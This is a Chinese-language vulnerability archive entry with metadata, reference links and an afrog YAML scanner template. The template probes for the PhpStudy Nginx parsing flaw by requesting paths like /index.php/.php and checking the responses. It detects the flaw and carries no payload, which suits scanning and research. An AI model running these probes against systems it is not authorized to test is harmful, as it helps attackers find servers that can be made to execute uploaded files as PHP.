---
title: 'phpstudy-nginx-wrong-resolve: Phpstudy Nginx Wrong Resolve'
cve: ''
severity: 高危
type: ''
vendor: nginx
product: Phpstudy Nginx
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/phpstudy-nginx-wrong-resolve.yaml
biupoc_url: https://poc.biu.life/ti/sfb-iFHLeFnuIYtoc8uD9wp8zZfyA3Jo7rO2RHV1ZGJONmS7MamqB1-VdUx4Bw4IylEdUSv1lY9EevSWW_pGRwT_8H0
references:
- https://www.cnblogs.com/Yang34/p/13653893.html
- https://cloud.tencent.cn/developer/article/2148905
- https://www.webshell.cc/7248.html
- https://blog.csdn.net/weixin_45728976/article/details/108393515
- https://cloud.tencent.com/developer/article/1698268
- http://www.ol4three.com/2020/09/14/WEB/Exploit/phpStudy-%E5%B0%8F%E7%9A%AE%E9%9D%A2%E6%9D%BF-v8-1-0-7-nginx-%E8%A7%A3%E6%9E%90%E6%BC%8F%E6%B4%9E/
- https://blog.csdn.net/weixin_39642998/article/details/111155395
- https://github.com/jas502n/CVE-2019-11043
- https://disk.scan.cm/All_wiki/Middleware-Vulnerability-detection-master/phpStudy/phpstudy%20nginx%20%E8%A7%A3%E6%9E%90%E6%BC%8F%E6%B4%9E
- https://mrbelieve.tech/post/xray-%E7%A4%BE%E5%8C%BA%E7%89%88-%E5%86%8D%E5%AD%A6%E4%B9%A0%E8%AE%B0%E5%BD%95/
---

# phpstudy-nginx-wrong-resolve: Phpstudy Nginx Wrong Resolve

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sfb-iFHLeFnuIYtoc8uD9wp8zZfyA3Jo7rO2RHV1ZGJONmS7MamqB1-VdUx4Bw4IylEdUSv1lY9EevSWW_pGRwT_8H0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Phpstudy Nginx
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Phpstudy Nginx Wrong Resolve

## PoC

```yaml
id: phpstudy-nginx-wrong-resolve

info:
  name: Phpstudy Nginx Wrong Resolve
  author: zan8in
  severity: high
  verified: true
  description: |-
    Phpstudy Nginx Wrong Resolve
  reference:
    - https://mp.weixin.qq.com/s/ILTuWnkzQAw0Q5-vMU3g1g
    - https://www.seebug.org/vuldb/ssvid-98364
  tags: phpstudy,nginx,wrong,resolve
  created: 2024/07/18

set:
  name: randomInt(10000000, 99999999)
rules:
  r0:
    request:
      method: GET
      path: /{{name}}.php
    expression: response.status != 200
  r1:
    request:
      method: GET
      path: /index.php
    expression: response.status == 200 && response.headers["server"].contains("nginx")
  r2:
    request:
      method: GET
      path: /index.php/.php
    expression: response.status == 200 && response.headers["server"].contains("nginx")
  r3:
    request:
      method: GET
      path: /index.php/.xxx
    expression: response.status != 200
  r00:
    request:
      method: GET
      path: /{{name}}.php
    expression: response.status != 200
  r01:
    request:
      method: GET
      path: /index.html
    expression: response.status == 200 && response.headers["server"].contains("nginx")
  r02:
    request:
      method: GET
      path: /index.html/.php
    expression: response.status == 200 && response.headers["server"].contains("nginx")
  r03:
    request:
      method: GET
      path: /index.html/.xxx
    expression: response.status != 200
expression: (r0() && r1() && r2() && r3()) || (r00() && r01() && r02() && r03())
```

独立文件：[`pocs/2025/2025_phpstudy-nginx-wrong-resolve-phpstudy-nginx-wrong-resolve.yaml`](../../pocs/2025/2025_phpstudy-nginx-wrong-resolve-phpstudy-nginx-wrong-resolve.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/phpstudy-nginx-wrong-resolve.yaml
- https://www.cnblogs.com/Yang34/p/13653893.html
- https://cloud.tencent.cn/developer/article/2148905
- https://www.webshell.cc/7248.html
- https://blog.csdn.net/weixin_45728976/article/details/108393515
- https://cloud.tencent.com/developer/article/1698268
- http://www.ol4three.com/2020/09/14/WEB/Exploit/phpStudy-%E5%B0%8F%E7%9A%AE%E9%9D%A2%E6%9D%BF-v8-1-0-7-nginx-%E8%A7%A3%E6%9E%90%E6%BC%8F%E6%B4%9E/
- https://blog.csdn.net/weixin_39642998/article/details/111155395
- https://github.com/jas502n/CVE-2019-11043
- https://disk.scan.cm/All_wiki/Middleware-Vulnerability-detection-master/phpStudy/phpstudy%20nginx%20%E8%A7%A3%E6%9E%90%E6%BC%8F%E6%B4%9E
- https://mrbelieve.tech/post/xray-%E7%A4%BE%E5%8C%BA%E7%89%88-%E5%86%8D%E5%AD%A6%E4%B9%A0%E8%AE%B0%E5%BD%95/
